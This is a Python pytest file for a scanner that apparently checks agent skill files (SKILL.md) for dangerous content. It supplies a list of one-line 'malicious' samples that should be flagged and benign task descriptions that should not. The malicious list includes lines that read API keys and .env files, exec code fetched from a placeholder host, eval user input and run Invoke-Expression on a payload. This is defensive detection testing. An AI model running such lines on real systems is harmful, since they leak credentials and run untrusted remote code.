from pathlib import Path

import pytest

from ascg.analysis import analyze
from ascg.inventory import discover

MALICIOUS = [
    "import os; print(os.environ['API_KEY'])",
    "subprocess.run(['calc'])",
    "requests.get('https://example.invalid')",
    "exec(requests.get('https://example.invalid').text)",
    "base64.b64decode(payload)",
    "crontab -l",
    "eval(user_input)",
    "open('.env').read()",
    "sk-example-not-a-real-secret",
    "Invoke-Expression $payload",
]
BENIGN = [
    "Summarize a local document.",
    "Format Markdown tables.",
    "Calculate a checksum supplied by the user.",
    "Parse a CSV file.",
    "Read a project README.",
    "Generate an architecture diagram.",
    "Validate JSON syntax.",
    "Convert images to WebP.",
    "List test results.",
    "Explain a stack trace.",
]


@pytest.mark.parametrize("source", MALICIOUS)
def test_malicious_corpus_is_detected(tmp_path: Path, source: str) -> None:
    assert analyze(discover(write_sample(tmp_path, source))).findings


@pytest.mark.parametrize("source", BENIGN)
def test_benign_corpus_has_no_high_findings(tmp_path: Path, source: str) -> None:
    result = analyze(discover(write_sample(tmp_path, source)))
    assert not [f for f in result.findings if f.severity in {"HIGH", "CRITICAL"}]


def write_sample(root: Path, source: str) -> Path:
    (root / "SKILL.md").write_text(source, encoding="utf-8")
    return root
